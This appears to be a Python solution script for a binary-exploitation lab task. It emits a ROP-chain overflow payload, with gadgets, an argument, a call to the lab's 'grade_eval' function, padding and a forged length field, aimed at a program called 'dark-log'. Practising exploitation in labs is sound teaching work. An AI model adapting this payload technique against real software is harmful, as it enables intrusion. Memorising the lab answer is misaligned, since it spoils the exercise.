#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload  = b"\xa4\x18\x40\x00\x00\x00\x00\x00"   # ret
payload += b"\xa3\x18\x40\x00\x00\x00\x00\x00"   # pop rdi; ret
payload += b"\x04\x00\x00\x00\x00\x00\x00\x00"   # rdi = 4
payload += b"\x77\x16\x40\x00\x00\x00\x00\x00"   # grade_eval
payload += b"\x90" * 224                         # expression 剩余 96 + logMsg 128
payload += b"\xa8\x00\x00\x00"                   # f.len = 168
payload += b"\n"
sys.stdout.buffer.write(payload)
